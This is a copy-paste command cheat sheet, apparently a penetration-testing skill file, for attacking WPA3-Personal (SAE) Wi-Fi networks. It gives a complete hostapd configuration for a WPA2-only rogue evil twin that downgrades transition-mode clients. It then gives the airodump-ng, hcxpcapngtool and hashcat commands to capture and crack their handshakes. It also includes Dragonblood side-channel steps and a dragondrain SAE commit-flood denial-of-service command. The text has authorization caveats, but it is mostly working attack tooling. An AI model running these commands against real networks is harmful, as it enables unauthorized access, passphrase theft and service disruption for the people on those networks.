# WPA3-Personal (SAE) Command Arsenal — `godmode-wpa3-sae`

Exhaustive, copy-paste set for the three WPA3-SAE paths: **transition-mode downgrade** (primary), **Dragonblood** side-channels (lab/unpatched only), and **SAE commit-flood DoS** (strict scope). Authorized/owned-lab only; attack only sanctioned SSIDs. SAE itself is **not** offline-crackable — never claim you can "crack a captured WPA3 handshake."

Legend: `wlan0mon` = monitor iface, `<CH>` = channel, `<BSSID>` = real AP MAC, `<ROGUE_BSSID>` = your twin's MAC.

---

## 1. Classify & fingerprint the SAE target

```bash
sudo airodump-ng -c <CH> --bssid <BSSID> -w sae wlan0mon
# AUTH column: SAE = WPA3-Personal. If SAE *and* PSK on the same SSID -> TRANSITION MODE (downgradeable).

# AKM suite (8 = SAE, 2 = PSK) and PMF bits
tshark -r sae-01.cap -Y "wlan.rsn.akms" -T fields \
  -e wlan.rsn.akms.type -e wlan.rsn.capabilities.mfpc -e wlan.rsn.capabilities.mfpr

# negotiated finite-cyclic group (side-channel relevance):
#   19 = ECP P-256, 20 = P-384, 21 = P-521, 28/29/30 = Brainpool (CVE-2019-13377 timing-prone)
tshark -r sae-01.cap -Y "wlan.fixed.group_id" -T fields -e wlan.fixed.group_id

# H2E vs hunting-and-pecking: H2E uses the SAE Password Identifier / status 126 handshake;
# presence of the SAE H2E "rejected groups" element or sae_pwe negotiation indicates H2E (side-channels closed).
```

## 2. PRIMARY — Transition-mode / security downgrade

Stand up a **WPA2-PSK-only** rogue on the real SSID/channel. SAE-capable clients in transition mode (and those without Transition Disable asserted) fall back to the WPA2 4-way handshake, which **is** offline-crackable. See `godmode-evil-twin` for full rogue-AP OPSEC.

```bash
# minimal WPA2-only hostapd.conf (advertise ONLY WPA2-PSK so SAE clients downgrade):
cat > rogue-wpa2.conf <<'EOF'
interface=wlan0
driver=nl80211
ssid=TargetSSID
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
# NOTE: a passphrase is required by hostapd but is irrelevant —
# you capture the client's EAPOL M1-M2 which is enough to attempt offline cracking.
wpa_passphrase=downgradedummy
ieee80211w=0
EOF
sudo hostapd rogue-wpa2.conf

# capture the EAPOL the downgraded client emits (separate monitor iface, locked to the rogue)
sudo airodump-ng -c <CH> --bssid <ROGUE_BSSID> -w downgrade wlan0mon

# convert + crack EXACTLY as WPA2-PSK (hand off to godmode-wpa2-psk for the full tiered strategy)
hcxpcapngtool --nonce-error-corrections=8 -o hash.hc22000 downgrade-01.cap
hashcat -m 22000 hash.hc22000 rockyou.txt -r rules/best66.rule -w 3 --status
hashcat -m 22000 hash.hc22000 --show
```

airgeddon and eaphammer/wifiphisher can automate the transition-downgrade evil-twin; airgeddon's "Evil Twin" menu has a WPA2 handshake-capture rogue that works for this. Keep it in scope and minimize airtime.

**SSID Confusion aid (CVE-2023-52424):** where credentials are reused across SSIDs/bands, a same-credential different-SSID twin (e.g. a 2.4 GHz twin of a 5 GHz SAE net) can draw clients and auto-disable their VPNs. Check for multi-band credential reuse during recon.

## 3. Dragonblood suite (lab / unpatched ≤2.8 only)

```bash
git clone https://github.com/vanhoefm/dragonblood && cd dragonblood
# components (follow the repo README for current flags — these are research PoCs):
#   dragonslayer : EAP-pwd attacks (identity/credential)
#   dragondrain  : SAE/EAP-pwd clogging DoS (see section 4)
#   dragontime   : capture + analyze SAE/EAP-pwd timing measurements (CVE-2019-13377, Brainpool)
#   dragonforce  : offline password-partitioning solver, consumes side-channel signatures

# Typical research-grade flow against YOUR OWN known-vulnerable lab AP:
#   1. force Brainpool / weak group via repeated group negotiation (Dragonblood group downgrade; no CVE)
#   2. collect many commit timings with dragontime
#   3. feed the leaked signature to dragonforce for a cheaper offline dictionary attack
# Reality: against patched (>=2.10) + H2E + PMF, this does NOT recover the password. Demonstrate the CLASS in lab.
```

Related CVE-2022-23303/23304: the cache-based variant survived the 2.9 fix and was only closed in 2.10 — if the target runs 2.9, note residual exposure and cite w1.fi/security/2022-1.

## 4. SAE commit-flood DoS (dragondrain) — STRICT scope only

```bash
# Floods SAE commit frames to exhaust AP CPU (anti-clogging tokens only partly mitigate).
# PMF does NOT prevent this. DESTRUCTIVE / availability-affecting — explicit DoS authorization + tight window.
# ./dragondrain -i wlan0mon -d <AP_BSSID>        # confirm current flags in the repo
```

## 5. Proving impact (safe, non-destructive)

```bash
# Downgrade PoC: show the SAE-capable client associating via WPA2 on your twin,
#   the resulting crackable hc22000, and (if cracked) an authorized connect:
nmcli dev wifi connect "TargetSSID" password "<RECOVERED_PSK>"
nmcli con down "TargetSSID"                  # disconnect; leave no rogue association
# Side-channel PoC: demonstrate on a known-vulnerable lab build; report the class + affected versions
#   for production rather than running intrusive co-location attacks on live users.
# DoS PoC: brief, bounded commit-flood only with explicit scope; stop immediately after.
```
